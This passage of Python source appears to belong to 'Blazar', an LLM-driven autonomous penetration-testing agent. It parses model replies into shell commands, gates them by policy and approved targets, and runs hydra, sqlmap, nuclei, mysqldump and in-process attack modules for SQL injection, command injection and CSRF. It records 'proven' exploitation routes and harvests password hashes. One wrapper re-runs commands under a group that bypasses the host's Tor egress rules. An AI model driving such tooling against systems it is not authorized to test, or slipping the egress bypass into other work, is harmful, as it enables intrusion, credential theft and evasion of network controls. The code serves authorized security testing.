                note="Redis unauthenticated PING evidenced",
                signal_only=True,
            )
        elif re.search(r"(?i)redis_version\s*:", output or ""):
            upsert_finding(
                state,
                tag="redis_unauth",
                source=evidence_id,
                note="Redis INFO without AUTH",
            )
            _record_access_proof(
                state,
                source=evidence_id,
                note="Redis unauthenticated INFO evidenced",
                signal_only=True,
            )
            maybe_stamp_redis_cve_2022_0543_candidate(
                state, output=output or "", source=evidence_id
            )
        else:
            maybe_stamp_redis_cve_2022_0543_candidate(
                state, output=output or "", source=evidence_id
            )
    if binary == "mysqldump" and conclusive:
        upsert_finding(
            state,
            tag="mysql_dump",
            source=evidence_id,
            note="mysqldump completed",
        )
        excerpt = " ".join((output or "").split())[:300]
        _record_access_proof(
            state,
            source=evidence_id,
            note=f"MySQL dump excerpt: {excerpt}" if excerpt else "MySQL dump ran",
        )
        mark_routes_for_command(
            state,
            command,
            status="proven",
            evidence_id=evidence_id,
            note="mysqldump proven",
        )

    book_list = list(playbooks or ([] if playbook is None else [playbook]))
    if playbook and playbook not in book_list:
        book_list.insert(0, playbook)
    # Always mark matching playbook steps done so inconclusive results still advance.
    for book in book_list:
        mark_playbook_progress(book, state, command)

    current = active_playbook(state, book_list, approved_targets=approved_targets) if book_list else playbook
    if current:
        state.playbook_id = str(current.get("id", state.playbook_id or ""))
    remaining = (
        playbook_remaining_steps(current, state, approved_targets=approved_targets) if current else []
    )
    gated_notes = [
        f"gated proposal: {item['tool']} ({item['gate']})"
        for item in suggest_gated_followups(state)
    ]
    state.todos = [
        *[f"{step.get('id')}: {step.get('objective')}" for step in remaining[:4] if isinstance(step, dict)],
        *gated_notes[:2],
    ][:8]

    # Stage 3: keep exploitation routes open from latest evidence.
    if approved_targets is not None:
        sync_targets = list(approved_targets)
    else:
        sync_targets = [
            str(item.get("name", "")).strip()
            for item in state.assets
            if str(item.get("name", "")).strip()
        ]
    if sync_targets:
        sync_routes_from_evidence(state, approved_targets=sync_targets, limit=10)
        # Re-apply status after harvest so brand-new routes match this command's outcome.
        if binary in {"hydra", "sqlmap", "nuclei", "blazar-probe"} and "[not executed]" not in lowered_out:
            tags_now = _finding_tags(state)
            if binary == "hydra":
                if "access_proof" in tags_now and _hydra_found_credentials(output):
                    mark_routes_for_command(
                        state,
                        command,
                        status="proven",
                        evidence_id=evidence_id,
                        note="hydra credential success",
                    )
                elif conclusive:
                    mark_routes_for_command(
                        state,
                        command,
                        status="attempted",
                        evidence_id=evidence_id,
                        note="hydra attempted without confirmed login",
                    )
            elif binary == "sqlmap":
                if "access_proof" in tags_now and _sqlmap_confirmed_injection(output):
                    mark_routes_for_command(
                        state,
                        command,
                        status="proven",
                        evidence_id=evidence_id,
                        note="sqlmap confirmed injectable parameter",
                    )
                elif conclusive:
                    mark_routes_for_command(
                        state,
                        command,
                        status="attempted",
                        evidence_id=evidence_id,
                        note="sqlmap negative / no confirmed injection",
                    )
            elif binary == "nuclei" and conclusive:
                # Fingerprint/version hits never prove a route. RCE oracle required
                # for proven — severity alone (e.g. CVE-2020-2551 critical) is not enough.
                nuc_hits = _parse_nuclei_hits(output)
                fingerprints, others = _partition_nuclei_hits(nuc_hits)
                has_oracle = _nuclei_output_has_rce_oracle(output)
                if others and has_oracle:
                    mark_routes_for_command(
                        state,
                        command,
                        status="proven",
                        evidence_id=evidence_id,
                        note="nuclei RCE oracle confirmed",
                    )
                else:
                    label = (
                        "nuclei fingerprint/version match (not confirmed RCE)"
                        if fingerprints and not others
                        else "nuclei template match (unconfirmed; no RCE oracle)"
                    )
                    mark_routes_for_command(
                        state,
                        command,
                        status="attempted",
                        evidence_id=evidence_id,
                        note=label,
                    )
            elif binary == "blazar-probe" and conclusive:
                low = (output or "").lower()
                kind = ((command or "").split()[1] if len((command or "").split()) > 1 else "")
                if kind == "xss" and "reflected canary" in low:
                    mark_routes_for_command(
                        state,
                        command,
                        status="proven",
                        evidence_id=evidence_id,
                        note="XSS reflection confirmed",
                    )
                elif kind == "csrf" and (
                    "state-change without anti-csrf" in low
                    or ("password changed" in low and "not confirmed" not in low)
                ):
                    mark_routes_for_command(
                        state,
                        command,
                        status="proven",
                        evidence_id=evidence_id,
                        note="CSRF state-change confirmed",
                    )
                else:
                    mark_routes_for_command(
                        state,
                        command,
                        status="attempted",
                        evidence_id=evidence_id,
                        note="blazar-probe completed",
                    )

    # Offline hashcat feed: stamp hash_candidate from dump/tool output when hashes appear.
    if conclusive and binary in {
        "sqlmap",
        "mysqldump",
        "mysql",
        "redis-cli",
        "blazar-attack",
        "cat",
        "john",
        "hashcat",
    }:
        if "hash_candidate" not in _finding_tags(state) or binary in {
            "sqlmap",
            "mysqldump",
            "redis-cli",
            "blazar-attack",
        }:
            stamp_hash_candidates_from_text(
                state, output or "", source=evidence_id
            )


def redact_secrets(text: str) -> str:
    """Prevent accidental credential material from entering logs or memory.

    Preserves hydra template placeholders (``^USER^`` / ``^PASS^``) so Stage 3
    route recipes stay executable after display/memory redaction.
    """

    def _replace(match: re.Match[str]) -> str:
        raw = match.group(0)
        if "^USER^" in raw or "^PASS^" in raw:
            return raw
        low = raw.lower()
        if "bearer" in low:
            # Authorization: Bearer <token> → Authorization: Bearer <redacted>
            return re.sub(
                r"(?i)(bearer)\s+\S+",
                r"\1 <redacted>",
                raw,
                count=1,
            )
        if low.lstrip().startswith("cookie:") or low.lstrip().startswith("set-cookie:"):
            key = raw.split(":", 1)[0]
            return f"{key}: <redacted>"
        if "=" in raw:
            return raw.split("=", 1)[0] + "=<redacted>"
        if ":" in raw:
            return raw.split(":", 1)[0] + ":<redacted>"
        return "<redacted>"

    return _SECRET_RE.sub(_replace, text)


# is_always_blocked / is_exploit_tool / confirm_waive_applies / STAGE2_AUTO — imported from policy_rails above.

def _safe_execute_via_sg_clearnet(
    command: str,
    *,
    mode: str,
    approved_targets: list[str],
    timeout: int,
    confirmed: bool,
    decision: PolicyDecision,
) -> ExecutionResult:
    """Re-enter ``safe_execute`` under ``sg clearnet`` for Tor OWNER bypass."""
    import base64
    import sys

    payload = {
        "command": command,
        "mode": mode,
        "approved": list(approved_targets),
        "timeout": int(timeout),
        "confirmed": bool(confirmed),
    }
    blob = base64.b64encode(json.dumps(payload).encode("utf-8")).decode("ascii")
    runner = (
        "import base64,json,os,sys\n"
        "os.environ['BLAZAR_CLEARNET_INNER']='1'\n"
        "os.environ['BLAZAR_CLEARNET_GID']='1'\n"
        "from agent_common import safe_execute\n"
        f"p=json.loads(base64.b64decode({blob!r}).decode())\n"
        "r=safe_execute(p['command'], mode=p['mode'], approved_targets=p['approved'], "
        "timeout=p['timeout'], confirmed=p['confirmed'])\n"
        "json.dump({'returncode': r.returncode, 'stdout': r.stdout, 'stderr': r.stderr, "
        "'timed_out': r.timed_out}, sys.stdout)\n"
    )
    env = os.environ.copy()
    env["BLAZAR_CLEARNET_INNER"] = "1"
    env["BLAZAR_CLEARNET_GID"] = "1"
    try:
        proc = subprocess.run(
            ["sg", "clearnet", "-c", f"{shlex.quote(sys.executable)} -c {shlex.quote(runner)}"],
            capture_output=True,
            text=True,
            timeout=max(30, int(timeout) + 45),
            check=False,
            env=env,
            cwd=str(Path(__file__).resolve().parent),
        )
    except subprocess.TimeoutExpired:
        return ExecutionResult(
            command,
            decision,
            124,
            "",
            "[sg clearnet] timed out wrapping safe_execute",
            True,
        )
    except OSError as exc:
        return ExecutionResult(
            command,
            decision,
            126,
            "",
            f"[sg clearnet] wrap failed: {exc}",
            False,
        )
    raw = (proc.stdout or "").strip()
    try:
        data = json.loads(raw) if raw else {}
    except json.JSONDecodeError:
        return ExecutionResult(
            command,
            decision,
            proc.returncode or 1,
            proc.stdout or "",
            (proc.stderr or "") + "\n[sg clearnet] non-JSON child output",
            False,
        )
    return ExecutionResult(
        command,
        decision,
        int(data.get("returncode") or 0),
        str(data.get("stdout") or ""),
        str(data.get("stderr") or proc.stderr or ""),
        bool(data.get("timed_out")),
    )


def safe_execute(
    command: str,
    *,
    mode: str = "unattended",
    approved_targets: Iterable[str] = ("localhost", "127.0.0.1", "::1"),
    timeout: int = 90,
    dry_run: bool = False,
    confirmed: bool = False,
) -> ExecutionResult:
    """Execute a validated argv pipeline without invoking a shell."""
    decision = policy_decision(command, mode=mode, approved_targets=approved_targets)
    # A supervised operator may explicitly approve a gated command.  This
    # never overrides destructive blocks or scope failures.
    if not decision.allowed and not (
        confirmed
        and decision.requires_confirmation
        and decision.class_name in {"gated", "requires_confirmation"}
    ):
        return ExecutionResult(command, decision, 126, "", f"[NOT EXECUTED] {decision.reason}")
    if dry_run:
        return ExecutionResult(command, decision, 0, "[DRY RUN] command accepted", "")

    # Tor-hostile hosts: when BLAZAR_CLEARNET_GID=1, re-enter under ``sg clearnet``
    # so urllib + children bypass Tor OWNER rules (setgid alone is not permitted).
    try:
        from egress_remediation import want_clearnet_gid

        need_sg = (
            want_clearnet_gid()
            and os.environ.get("BLAZAR_CLEARNET_INNER", "") != "1"
            and bool(shutil.which("sg"))
        )
    except Exception:  # noqa: BLE001
        need_sg = False
    if need_sg:
        return _safe_execute_via_sg_clearnet(
            command,
            mode=mode,
            approved_targets=list(approved_targets),
            timeout=timeout,
            confirmed=confirmed,
            decision=decision,
        )

    # In-process XSS/CSRF surface probes (no external binary).
    if command_binary(command) == "blazar-probe":
        parts = (command or "").split()
        kind = parts[1] if len(parts) > 1 else ""
        target = parts[2] if len(parts) > 2 else ""
        code, stdout, stderr = run_blazar_probe(kind, target)
        return ExecutionResult(command, decision, code, stdout, stderr, False)

    # In-process dual curl -sI (METATRON-style header recon).
    if command_binary(command) == "blazar-headers":
        parts = (command or "").split()
        target = parts[1] if len(parts) > 1 else ""
        code, stdout, stderr = run_blazar_headers(target)
        return ExecutionResult(command, decision, code, stdout, stderr, False)

    # N9.1/N9.2 + N10.5: capped GET surface dig / soft404 / source_leak (no POST).
    if command_binary(command) == "blazar-surface":
        from blazar_core.surface_dig import (
            run_blazar_soft404,
            run_blazar_source_leak,
            run_blazar_surface,
        )

        parts = (command or "").split()
        if len(parts) > 2 and parts[1].lower() == "soft404":
            code, stdout, stderr = run_blazar_soft404(parts[2])
        elif len(parts) > 2 and parts[1].lower() in {"source_leak", "source-leak"}:
            code, stdout, stderr = run_blazar_source_leak(parts[2])
        else:
            target = parts[1] if len(parts) > 1 else ""
            code, stdout, stderr = run_blazar_surface(target)
        return ExecutionResult(command, decision, code, stdout, stderr, False)

    # Tor/edge-ACL egress remediation (changeid + clearnet re-probe).
    if command_binary(command) == "blazar-egress":
        from egress_remediation import run_blazar_egress

        parts = (command or "").split()
        code, stdout, stderr = run_blazar_egress(parts[1:])
        return ExecutionResult(command, decision, code, stdout, stderr, False)

    # In-process offensive modules (login/sqli/cmdi/upload/xss/csrf/standing).
    if command_binary(command) == "blazar-attack":
        from exploit_engine import run_attack

        parts = (command or "").split()
        kind = parts[1] if len(parts) > 1 else ""
        target = parts[2] if len(parts) > 2 else ""
        # Preserve full URL if path has spaces glued (shouldn't); join remaining tokens.
        if len(parts) > 3:
            target = " ".join(parts[2:])
        code, stdout, stderr = run_attack(kind, target)
        return ExecutionResult(command, decision, code, stdout, stderr, False)

    stages = _parse_pipeline(command)
    processes: list[subprocess.Popen[str]] = []
    previous_stdout = None
    try:
        from egress_remediation import wrap_argv_clearnet

        wrap = wrap_argv_clearnet
    except Exception:  # noqa: BLE001
        wrap = lambda a: list(a)  # noqa: E731
    try:
        for index, argv in enumerate(stages):
            run_argv = wrap(list(argv))
            process = subprocess.Popen(
                run_argv,
                # Never inherit operator stdin — CONFIRM pipe must not answer sqlmap prompts.
                stdin=previous_stdout if previous_stdout is not None else subprocess.DEVNULL,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True,
                env=os.environ.copy(),
                # New session so timeout can kill hydra/nuclei worker children too.
                start_new_session=True,
            )
            if previous_stdout is not None:
                previous_stdout.close()
            previous_stdout = process.stdout
            processes.append(process)

        last = processes[-1]
        try:
            stdout, stderr = last.communicate(timeout=timeout)
            timed_out = False
        except subprocess.TimeoutExpired:
            for process in processes:
                try:
                    os.killpg(process.pid, 9)
                except (ProcessLookupError, PermissionError, OSError):
                    process.kill()
            stdout, stderr = last.communicate()
            timed_out = True
        # Reap earlier pipeline processes and preserve their stderr.
        earlier_stderr = []
        for process in processes[:-1]:
            _, stage_stderr = process.communicate(timeout=5)
            if stage_stderr:
                earlier_stderr.append(stage_stderr)
        stderr = "\n".join(earlier_stderr + [stderr or ""])
        return ExecutionResult(
            command,
            decision,
            124 if timed_out else last.returncode,
            stdout or "",
            stderr,
            timed_out,
        )
    except (OSError, ValueError) as exc:
        for process in processes:
            if process.poll() is None:
                process.kill()
        return ExecutionResult(command, decision, 127, "", str(exc))


def load_master_prompt() -> str:
    return MASTER_PROMPT_PATH.read_text(encoding="utf-8").strip() if MASTER_PROMPT_PATH.exists() else ""


def load_app_class_skill(app_class: str) -> str:
    """Load a short skill pack for an inferred app-class (dvwa/graphql/rest/weblogic)."""
    key = re.sub(r"[^a-z0-9_-]+", "", (app_class or "").strip().lower())
    aliases = {
        "rest_api": "rest",
        "restapi": "rest",
        "oracle_weblogic": "weblogic",
        "dvwa_web": "dvwa",
    }
    key = aliases.get(key, key)
    if not key:
        return ""
    path = SKILLS_DIR / f"{key}.md"
    if not path.is_file():
        return ""
    try:
        text = path.read_text(encoding="utf-8").strip()
    except OSError:
        return ""
    # Keep payload small for the action brain context window.
    return text[:2500]


def session_app_class(state: SessionState) -> str:
    """Best-effort app_class from findings note."""
    note = _finding_note(state, "app_class")
    if not note:
        return ""
    # Notes look like "dvwa (title=...)" or bare "graphql".
    token = note.split()[0].strip().lower().strip("(),;")
    return token


def lookup_cve_remediations(product: str, *, limit: int = 3) -> list[str]:
    """Optional DuckDuckGo HTML scrape for CVE remediation hints (opt-in).

    Enable with ``BLAZAR_CVE_LOOKUP=1``. Never invents CVEs when lookup fails —
    returns [] on any error. Soft tips only; no exploit payloads.
    """
    if str(os.environ.get("BLAZAR_CVE_LOOKUP", "0")).strip() not in {"1", "true", "yes"}:
        return []
    clean = " ".join((product or "").split())[:80]
    if len(clean) < 3:
        return []
    query = quote_plus(f"{clean} CVE remediation patch")
    url = f"https://html.duckduckgo.com/html/?q={query}"
    try:
        req = Request(
            url,
            headers={"User-Agent": "Blazar/cve-lookup (authorized research)"},
            method="GET",
        )
        with build_opener().open(req, timeout=12) as resp:
            body = resp.read().decode("utf-8", errors="replace")
    except (HTTPError, URLError, TimeoutError, OSError, ValueError):
        return []
    tips: list[str] = []
    # Pull result titles; keep high-level only.
    for match in re.finditer(
        r'(?is)class="result__a"[^>]*>(.*?)</a>',
        body,
    ):
        title = re.sub(r"<[^>]+>", "", match.group(1))
        title = " ".join(html.unescape(title).split())
        if not title or len(title) < 12:
            continue
        low = title.lower()
        if "cve-" not in low and "vulnerab" not in low and "patch" not in low:
            continue
        tip = f"CVE research hint (verify manually): {title[:160]}"
        if tip not in tips:
            tips.append(tip)
        if len(tips) >= max(1, limit):
            break
    return tips


def response_content(response: Any) -> str:
    """Read message content from both Ollama dict and Pydantic responses."""
    if isinstance(response, dict):
        message = response.get("message", {})
    else:
        message = getattr(response, "message", None)

    if isinstance(message, dict):
        content = message.get("content", "")
    else:
        content = getattr(message, "content", "") if message is not None else ""
    if isinstance(content, str) and content.strip():
        return content.strip()

    # Support response objects exposing their serialized model representation.
    model_dump = getattr(response, "model_dump", None)
    if callable(model_dump):
        try:
            payload = model_dump()
            if isinstance(payload, dict):
                nested = payload.get("message", {})
                if isinstance(nested, dict):
                    content = nested.get("content", "")
                    if isinstance(content, str) and content.strip():
                        return content.strip()
        except Exception:
            pass
    return ""


def strip_think(text: str) -> str:
    text = re.sub(r"<think>.*?</think>", "", text or "", flags=re.IGNORECASE | re.DOTALL)
    if "</think>" in text and "<think>" not in text:
        text = re.sub(r"^.*?</think>", "", text, flags=re.IGNORECASE | re.DOTALL)
    return text.strip()


def _first_json_object(text: str) -> dict[str, Any] | None:
    decoder = json.JSONDecoder()
    for match in re.finditer(r"\{", text):
        try:
            value, _ = decoder.raw_decode(text[match.start() :])
            if isinstance(value, dict):
                return value
        except json.JSONDecodeError:
            continue
    return None


def extract_action(reply: str) -> AgentAction:
    """Parse the model contract while tolerating legacy tags and code fences.

    N54: truncate ``rationale`` to ``RATIONALE_MAX_CHARS`` on parse (schema
    also caps). Deep-profile requirement that run has rationale is enforced in
    ``response_needs_model_fallback`` / Ollama micro-retry — not here — so
    cheap profile and legacy ``<cmd>`` paths still parse.
    """
    clean = strip_think(reply)
    payload = _first_json_object(clean)
    if payload:
        kind = str(payload.get("action", payload.get("kind", ""))).lower().strip()
        if kind in {"run", "command"}:
            rationale = str(payload.get("rationale", "")).strip()[:RATIONALE_MAX_CHARS]
            return AgentAction(
                "run",
                str(payload.get("command", "")).strip(),
                rationale,
                str(payload.get("objective", "")).strip(),
                raw=clean,
            )
        if kind in {"report", "final"}:
            refs = payload.get("evidence_refs", [])
            if not isinstance(refs, list):
                refs = []
            return AgentAction(
                "report",
                report=str(payload.get("summary", payload.get("report", ""))).strip(),
                evidence_refs=tuple(str(ref) for ref in refs),
                confidence=float(payload["confidence"]) if payload.get("confidence") is not None else None,
                raw=clean,
            )
        if kind in {"ask_scope", "clarify"}:
            return AgentAction("ask_scope", report=str(payload.get("question", "")).strip(), raw=clean)

    cmd_match = re.search(r"<cmd>\s*(.*?)\s*</cmd>", clean, re.DOTALL | re.IGNORECASE)
    if cmd_match:
        return AgentAction("run", command=cmd_match.group(1).strip(), raw=clean)
    final_match = re.search(r"^\s*FINAL:\s*(.*)$", clean, re.DOTALL | re.IGNORECASE)
    if final_match:
        return AgentAction("report", report=final_match.group(1).strip(), raw=clean)
    fence = re.search(r"```(?:bash|sh|shell|console)?\s*\n(.*?)```", clean, re.DOTALL | re.IGNORECASE)
    if fence and not re.search(r"\bFINAL:", clean, re.IGNORECASE):
        return AgentAction("run", command=textwrap.dedent(fence.group(1)).strip(), raw=clean)
    return AgentAction("invalid", raw=clean)


def summarize_result(result: ExecutionResult, max_chars: int = 300) -> str:
    excerpt = " ".join(redact_secrets(result.combined_output).split())[:max_chars]
    return f"rc={result.returncode}; {excerpt or 'no output'}"


def write_jsonl(path: Path, rows: Iterable[dict[str, Any]]) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("a", encoding="utf-8") as handle:
        for row in rows:
            handle.write(json.dumps(row, ensure_ascii=False, sort_keys=True) + "\n")

# N8.6 — public recipe entry lives in exploit_recipes (ranking + limit).
from blazar_core.exploit_recipes import exploit_path_recipes  # noqa: E402
